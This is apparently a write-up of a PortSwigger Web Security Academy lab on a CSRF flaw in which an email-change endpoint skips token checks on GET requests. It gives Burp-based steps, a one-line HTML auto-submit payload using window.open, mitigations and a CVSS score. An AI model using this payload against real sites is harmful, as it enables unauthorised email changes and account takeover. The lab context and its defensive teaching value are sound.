# <span style="color:#1a365d;">Title: Cross-Site Request Forgery Bypassing Token Check via GET Request Method</span>

## <span style="color:#2b6cb0;">Description</span>
The email update endpoint validates CSRF tokens only when the request method is POST. The backend endpoint also processes GET request parameters to execute the email change, but skips token validation for GET requests. This allows an attacker to bypass anti-CSRF defenses.

## <span style="color:#2b6cb0;">Steps to Exploit</span>
1. Intercept the POST /my-account/change-email request.
2. In Burp Suite, convert the request method to GET.
3. Remove the csrf parameter from the URL query string.
4. Send the request and confirm that the server updates the email without a token.
5. Create an exploit HTML file using GET request parameters to execute the change.
6. Deliver the exploit to the victim.

## <span style="color:#2b6cb0;">Proof of Concept</span>
Generated link: https://0af7002903ddc72c818c574600ce0059.web-security-academy.net/




![img](images/Lab_12_CSRF_Method_Validation/1.png)



![img](images/Lab_12_CSRF_Method_Validation/2.png)

It is a POST request:



![img](images/Lab_12_CSRF_Method_Validation/3.png)

Change the method to GET:

/my-account/change-email?email=test3%40test.com




![img](images/Lab_12_CSRF_Method_Validation/4.png)

You get a redirection code, if you follow it the email is updated:



![img](images/Lab_12_CSRF_Method_Validation/5.png)



![img](images/Lab_12_CSRF_Method_Validation/6.png)


Payload:

```
<body onload="window.open('https://0af7002903ddc72c818c574600ce0059.web-security-academy.net/my-account/change-email?email=test3%40test.com')">
```



![img](images/Lab_12_CSRF_Method_Validation/7.png)


## <span style="color:#2b6cb0;">Impact</span>
• Anti-CSRF defense bypass.
• Unauthorized profile changes and account takeover.

## <span style="color:#2b6cb0;">Mitigation / Remediation</span>
1. Restrict state-changing operations to POST/PUT methods only.
2. Enforce anti-CSRF validation across all methods supported by the routing handler.


## <span style="color:#2b6cb0;">CVSS Score</span>
CVSS v3.1 Score: 8.1 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N

## <span style="color:#2b6cb0;">CVSS Justification</span>
Attack Vector: Network (Exploitable remotely through a web request)
Attack Complexity: Low (No special conditions required)
Privileges Required: None (Attacker does not need Authentication)
User Interaction: Required (Victim must click the malicious link)
Scope: Unchanged (Impact remains within the application)
Confidentiality Impact: High (Account compromise)
Integrity Impact: High (Unauthorized modification of email)
Availability Impact: None (No service disruption observed)
